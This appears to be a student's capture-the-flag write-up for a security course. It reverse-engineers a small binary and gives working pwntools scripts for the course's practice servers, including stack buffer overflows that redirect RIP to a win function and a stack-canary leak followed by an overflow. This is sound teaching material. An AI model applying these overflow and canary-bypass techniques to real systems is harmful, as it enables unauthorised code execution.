# re1.png / re.c

## General overview of problems faced

- figuring out what 0x539 means as it has a deep history.
- researching what leet stands and what's the connection it has with 0x539
- understanding the registers, specifically the order of the arguments.

## Script/Command used

```c
#include <stdio.h>

int main(int argc, char **argv) {
	int input;

	scanf("%d", &input)

	if (input != 1337) {
		puts("Your not so leet!")
	} else {
		puts("Your so leet!")
	}

	return 1;
}
```

## Brief Explaination

- dword [rbp-0x14 {argc_1}], refers to the `int argc` that is usually seen from a main function's method signature.
- likewise qword [rbp-0x14 {argc_1}], refers to the `char **argv`.
- there's two arguments to scanf, which rdi and rsi contains the 1st and 2nd arguments respectively.
- the rsi was a 4 bytes type, which means its an integer; the rdi was obviously the format string part, and since we determine that the scanf is writing into the rsi, which is an integer, then the most appropriate format string is `%d`
- Next, we check if the input from the scanf is not equal to 0x539, then puts something, otherwise puts "Your so leet!".
- Finally, the main function would normally return 0, but in this case, it is returning 1 instead, due to the instruction "mov eax, 0x1".

# bestsecurity

## General overview of problems faced

- understanding what `strncmp` does
- figuring out what I need to change to match the the first argument passed into `strncmp`

## Script/Command used

```python
from pwn import *

p = remote('6447.lol', 2001)

payload = b'A' * 135 + (b'12345678')

p.sendline(payload)

p.interactive()
```

## Brief Explaination

- I noticed the stack frame size is 144 bytes
- The buffer size that i need to overflow was from 0x90 to 0x9, which was 135 bytes
- Finally, match the fixed string "12345678" by changing the variable stored at rbp-0x9 with "12345678"

# blind

## General overview of problems faced

- Understanding that i need to overflow the RBP and RIP
- setting the RIP to the win function's address

## Script/Command used

```python
from pwn import *

p = remote('6447.lol', 2002)

win = 0x000401196
payload = b"A" * 64 + b'B' * 8 + p64(win)
p.sendline(payload)

p.interactive()
```

## Brief Explaination

- I noticed there's a stack frame size of 64 bytes for vuln
- I know I need to overflow the RBP of 8 bytes due to a 64 bit architecture.
- Finally, setting the RIP too the win function's address

# jump

## General overview of problems faced

- Understanding that i need to overflow the RBP and RIP
- retrieving the win function's address from the server's print
- getting the correct buffer size to overflow wasn't intuitive or easily seen from binary ninja,
  which i used gdb to determine by examing the last character of my input that enters the RBP.
- setting the RIP to the win function's address

## Script/Command used

```python
from pwn import *

p = remote('6447.lol', 2003)

p.recvuntil("at ")
ext = p.recvline().strip()
ptr = int(ext, 16)
payload = b"A" * 64 + b'B' * 8 + p64(ptr)
p.sendline(payload)

p.interactive()
```

## Brief Explaination

- From GDB, the overflow size was 64 bytes.
- I know I need to overflow the RBP of 8 bytes due to a 64 bit architecture.
- Finally, setting the RIP to the win function's address

# stack-dump

## General overview of problems faced

- Figuring out how to get the random canary that seems impossible to get since it is generated from `fs:28`
- Understanding the various options in the `menu` function.

## Script/Command used

```python
from pwn import *

p = remote('6447.lol', 2004)

p.recvuntil(b"pointer ")
ext = p.recvline().strip()
log.info(f"{ext}")
canary_addr = p64(int(ext, 16) + 65)

p.sendline(b'i')
p.sendline(canary_addr + b'\n')

p.sendline(b'd')

p.recvuntil(b'at ')

ext2 = p.recvline().strip()
log.info(f"{ext2}")
canary = ext2.split(b": ")[1]
canary2 = ext2.split(b": ")[1][0:8]

log.info(f"{canary}")
log.info(f"{u64(canary2)}")

p.sendline(b'i')
win = 0x4012f6
overflow_till_canary = b'A' * 56
overflow_after_canary = b'a' * 16
rbp = b'A' * 8
rip = p64(win)
p.sendline(overflow_till_canary + canary2 + overflow_after_canary + rbp + rip + b'\n')

p.sendline(b'q')

p.interactive()
```

## Brief Explaination

- From reading the codebase, I noticed there's an option that leaks
  content at a certain address, which was the option 'd'.
- But to dump the address, i need to input that canary address,
  which I can get by adding to the leaked stack pointer address from the option 'i'.
- after dumping the canary out, I need to extract only the first 8 bytes from it even
  if there's 24 bytes available memory allocated from it due to the instruction 'qword'
- Next, back to the option 'i' that has a getc function that I would use to overflow my payload.
- Since the canary exist at 0x18 and it is only 8 bytes long, I need to overflow 56 bytes prior to the canary
  and 16 bytes after the canary, which totals to 80 bytes, the size of the stack frame.
- I know I need to overflow the RBP of 8 bytes due to a 64 bit architecture.
- Finally, setting the RIP to the win function's address.
